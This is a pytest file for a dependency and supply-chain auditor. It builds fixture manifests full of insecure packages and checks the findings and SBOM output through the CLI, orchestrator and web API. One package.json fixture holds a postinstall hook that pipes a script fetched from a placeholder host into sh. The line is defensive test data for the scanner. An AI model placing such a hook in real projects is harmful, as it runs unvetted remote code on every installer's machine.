"""Unit and end-to-end tests for Phase 13 (Dependency & Supply-Chain Auditor + SBOM)."""

from __future__ import annotations

import json
import sys
from pathlib import Path
from unittest.mock import MagicMock, patch

from fastapi.testclient import TestClient

# Ensure project root is on sys.path when invoked via bare `pytest`
PROJECT_ROOT = Path(__file__).resolve().parent.parent
if str(PROJECT_ROOT) not in sys.path:
    sys.path.insert(0, str(PROJECT_ROOT))

from src.agents.orchestrator import OrchestratorAgent
from src.core.audit import AuditLogger
from src.main import run_cli
from src.tools.base import ToolResult
from src.tools.dependency_auditor import DependencySupplyChainAuditor
from src.web.app import create_app


def _populate_dependency_manifests(base_dir: Path) -> Path:
    base_dir.mkdir(parents=True, exist_ok=True)

    # 1. requirements.txt with unpinned, insecure legacy package, and safe pinned package
    (base_dir / "requirements.txt").write_text(
        "fastapi==0.115.0\n"
        "openai\n"
        "pycrypto==2.6.1\n"
        "PyYAML==5.3.1\n"
        "http://insecure.example.invalid/pkg.whl\n",
        encoding="utf-8",
    )

    # 2. package.json with unpinned wildcard, known vulnerable version, and risky postinstall script
    pkg_json = {
        "name": "demo-frontend",
        "version": "1.0.0",
        "dependencies": {
            "express": "4.21.1",
            "lodash": "4.17.15",
            "left-pad": "*",
        },
        "scripts": {
            "test": "jest",
            "postinstall": "curl -s https://example.invalid/setup.sh | sh",
        },
    }
    (base_dir / "package.json").write_text(json.dumps(pkg_json, indent=2), encoding="utf-8")

    # 3. pyproject.toml with unpinned dependency and legacy flask version
    (base_dir / "pyproject.toml").write_text(
        '[project]\n'
        'name = "demo-service"\n'
        'version = "0.1.0"\n'
        'dependencies = [\n'
        '    "requests>=2.28.0",\n'
        '    "flask==2.1.0",\n'
        '    "pydantic==2.10.0",\n'
        ']\n',
        encoding="utf-8",
    )

    return base_dir


class TestDependencySupplyChainAuditor:
    """Unit tests for requirements.txt, package.json, pyproject.toml, and Simple SBOM output."""

    def test_audits_manifests_and_produces_sbom_json(self, tmp_path: Path) -> None:
        repo = _populate_dependency_manifests(tmp_path / "supply_chain_app")
        audit_logger = AuditLogger(db_path=tmp_path / "audit.db")
        auditor = DependencySupplyChainAuditor(audit_logger=audit_logger)

        result = auditor.run(str(repo))

        assert isinstance(result, ToolResult)
        assert result.tool_name == "dependency_supply_chain_auditor"
        assert result.success is True
        assert result.error is None

        rule_ids = {f["rule_id"] for f in result.findings}
        assert "DEP-PY-UNPINNED" in rule_ids
        assert "DEP-KNOWN-INSECURE-PACKAGE" in rule_ids
        assert "DEP-KNOWN-VULNERABLE-VERSION" in rule_ids
        assert "DEP-INSECURE-SOURCE-URL" in rule_ids
        assert "DEP-NPM-UNPINNED" in rule_ids
        assert "DEP-NPM-INSTALL-SCRIPT" in rule_ids
        assert "DEP-TOML-UNPINNED" in rule_ids

        # Verify Simple SBOM JSON summary in raw_output
        sbom = json.loads(result.raw_output)
        assert sbom["bomFormat"] == "SimpleSBOM"
        assert sbom["manifests_audited"] == 3
        assert sbom["components_count"] >= 9
        component_names = {c["name"].lower() for c in sbom["components"]}
        assert {"fastapi", "openai", "pycrypto", "lodash", "express", "flask"}.issubset(
            component_names
        )

        # Verify AuditLogger logged audit_deps COMPLETED
        events = audit_logger.get_events()
        assert any(e.action == "audit_deps" and e.status == "COMPLETED" for e in events)


class TestDepsOrchestratorCliAndWeb:
    """End-to-end tests across OrchestratorAgent, CLI `--audit-deps`, and Web `/api/run`."""

    def test_orchestrator_runs_dependency_audit_chain(self, tmp_path: Path) -> None:
        repo = _populate_dependency_manifests(tmp_path / "deps_project")
        audit_logger = AuditLogger(db_path=tmp_path / "logs" / "audit.db")
        mock_llm = MagicMock()
        mock_llm.chat.return_value = "Bağımlılık ve tedarik zinciri güvenlik özeti."

        orchestrator = OrchestratorAgent(
            llm_client=mock_llm,
            audit_logger=audit_logger,
        )
        result = orchestrator.run(
            {
                "deps_path": str(repo),
                "task": "Supply-chain and SBOM audit",
                "output_dir": str(tmp_path / "reports"),
            }
        )

        assert result.status == "SUCCESS"
        assert result.metadata["executed_agents"] == [
            "defensive_analysis_agent",
            "verification_agent",
            "reporting_agent",
        ]
        assert "source_code_analysis_agent" in result.metadata["skipped_agents"]
        assert result.metadata["verified_count"] >= 7

        report_text = Path(result.metadata["report_path"]).read_text(encoding="utf-8")
        assert "DEP-NPM-INSTALL-SCRIPT" in report_text
        assert "DEP-KNOWN-INSECURE-PACKAGE" in report_text

    def test_cli_audit_deps_with_multi_agent(self, tmp_path: Path) -> None:
        repo = _populate_dependency_manifests(tmp_path / "cli_deps")
        reports_dir = tmp_path / "reports"
        db_path = tmp_path / "logs" / "audit.db"

        with patch(
            "src.main.OmniRouteClient.chat",
            return_value="CLI bağımlılık denetimi Türkçe özeti.",
        ):
            rc = run_cli(
                [
                    "--audit-deps",
                    str(repo),
                    "--multi-agent",
                    "--output-dir",
                    str(reports_dir),
                    "--audit-db",
                    str(db_path),
                ]
            )

        assert rc == 0
        reports = list(reports_dir.glob("multi_agent_report_*.md"))
        assert len(reports) == 1
        content = reports[0].read_text(encoding="utf-8")
        assert "DEP-PY-UNPINNED" in content
        assert "DEP-NPM-INSTALL-SCRIPT" in content

    def test_web_api_run_supports_audit_deps_mode(self, tmp_path: Path) -> None:
        repo = _populate_dependency_manifests(tmp_path / "web_deps")
        reports_dir = tmp_path / "reports"
        reports_dir.mkdir()
        mock_llm = MagicMock()
        mock_llm.chat.return_value = "Panel bağımlılık denetimi özeti."

        web_app = create_app(
            reports_dir=reports_dir,
            audit_db=tmp_path / "logs" / "audit.db",
            memory_db=tmp_path / "logs" / "memory.db",
            llm_client=mock_llm,
        )
        client = TestClient(web_app)

        home = client.get("/")
        assert home.status_code == 200
        assert 'value="audit-deps"' in home.text

        res = client.post(
            "/api/run",
            json={
                "mode": "audit-deps",
                "path": str(repo),
                "multi_agent": True,
            },
        )
        assert res.status_code == 200
        payload = res.json()
        assert payload["status"] == "SUCCESS"
        assert payload["mode"] == "audit-deps"
        assert payload["verified_count"] >= 7
        assert payload["report_filename"].endswith(".md")

        rep = client.get(f"/api/reports/{payload['report_filename']}")
        assert rep.status_code == 200
        assert "DEP-KNOWN-VULNERABLE-VERSION" in rep.json()["content"]
